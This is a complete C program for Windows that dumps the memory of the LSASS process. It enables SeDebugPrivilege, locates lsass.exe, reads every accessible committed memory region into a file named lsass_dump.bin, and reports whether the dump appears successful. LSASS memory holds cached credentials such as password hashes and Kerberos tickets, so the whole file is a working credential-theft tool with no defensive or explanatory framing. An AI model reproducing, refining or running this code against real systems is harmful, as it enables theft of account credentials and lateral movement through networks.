#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <wchar.h>

#define DUMP_FILE "lsass_dump.bin"

// Enable SeDebugPrivilege
BOOL EnableDebugPrivilege() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        printf("[!] OpenProcessToken failed. Error: %lu\n", GetLastError());
        return FALSE;
    }

    if (!LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) {
        printf("[!] LookupPrivilegeValue failed. Error: %lu\n", GetLastError());
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        printf("[!] AdjustTokenPrivileges failed. Error: %lu\n", GetLastError());
        CloseHandle(hToken);
        return FALSE;
    }

    CloseHandle(hToken);
    return TRUE;
}

// Function to get the PID of lsass.exe
DWORD GetLsassPid() {
    DWORD lsassPid = 0;
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        wprintf(L"[!] Failed to create process snapshot.\n");
        return 0;
    }

    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (_wcsicmp(pe32.szExeFile, L"lsass.exe") == 0) {
                lsassPid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    } else {
        wprintf(L"[!] Failed to enumerate processes.\n");
    }

    CloseHandle(hSnapshot);
    return lsassPid;
}

// Function to dump LSASS memory
int DumpLsassMemory(DWORD pid) {
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProcess) {
        printf("[!] OpenProcess failed. Error: %lu\n", GetLastError());
        return 1;
    }

    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);

    MEMORY_BASIC_INFORMATION memInfo;
    SIZE_T bytesRead;
    SIZE_T totalDumped = 0;  // Track total bytes written

    FILE *dumpFile = fopen(DUMP_FILE, "wb");
    if (!dumpFile) {
        printf("[!] Failed to open dump file for writing.\n");
        CloseHandle(hProcess);
        return 1;
    }

    unsigned char *buffer = (unsigned char *)malloc(sysInfo.dwPageSize);
    if (!buffer) {
        printf("[!] Failed to allocate buffer.\n");
        fclose(dumpFile);
        CloseHandle(hProcess);
        return 1;
    }

    unsigned char *addr = 0;
    while (addr < (unsigned char *)sysInfo.lpMaximumApplicationAddress) {
        if (VirtualQueryEx(hProcess, addr, &memInfo, sizeof(memInfo)) == 0) {
            break;
        }

        if ((memInfo.State == MEM_COMMIT) && 
            (memInfo.Protect != PAGE_NOACCESS) && 
            !(memInfo.Protect & PAGE_GUARD)) {

            SIZE_T regionSize = memInfo.RegionSize;
            unsigned char *regionBase = (unsigned char *)memInfo.BaseAddress;

            SIZE_T offset = 0;
            while (offset < regionSize) {
                SIZE_T toRead = sysInfo.dwPageSize;
                if (offset + toRead > regionSize) {
                    toRead = regionSize - offset;
                }

                if (ReadProcessMemory(hProcess, regionBase + offset, buffer, toRead, &bytesRead)) {
                    fwrite(buffer, 1, bytesRead, dumpFile);
                    totalDumped += bytesRead;
                } else {
                    memset(buffer, 0, toRead);
                    fwrite(buffer, 1, toRead, dumpFile);
                    totalDumped += toRead;
                }
                offset += toRead;
            }
        }
        addr += memInfo.RegionSize;
    }

    free(buffer);
    fclose(dumpFile);
    CloseHandle(hProcess);

    printf("[+] LSASS memory dumped to %s\n", DUMP_FILE);
    printf("[+] Total dumped: %.2f MB (%llu bytes)\n", (double)totalDumped / (1024.0 * 1024.0), totalDumped);

    // Simple check: Was it a tiny dump?
    if (totalDumped < 10 * 1024 * 1024) {
        printf("[!] Warning: Dump file is very small (<10MB). Dump may be incomplete or failed.\n");
    } else {
        printf("[+] Dump appears successful based on size.\n");
    }

    return 0;
}


int main() {
    wprintf(L"[*] Enabling SeDebugPrivilege...\n");
    if (!EnableDebugPrivilege()) {
        printf("[!] Failed to enable SeDebugPrivilege.\n");
        return 1;
    }

    wprintf(L"[*] Locating LSASS process...\n");
    DWORD lsassPid = GetLsassPid();
    if (lsassPid == 0) {
        wprintf(L"[!] LSASS process not found.\n");
        return 1;
    }
    wprintf(L"[+] LSASS PID: %lu\n", lsassPid);

    if (DumpLsassMemory(lsassPid) != 0) {
        printf("[!] Failed to dump LSASS memory.\n");
        return 1;
    }

    return 0;
}
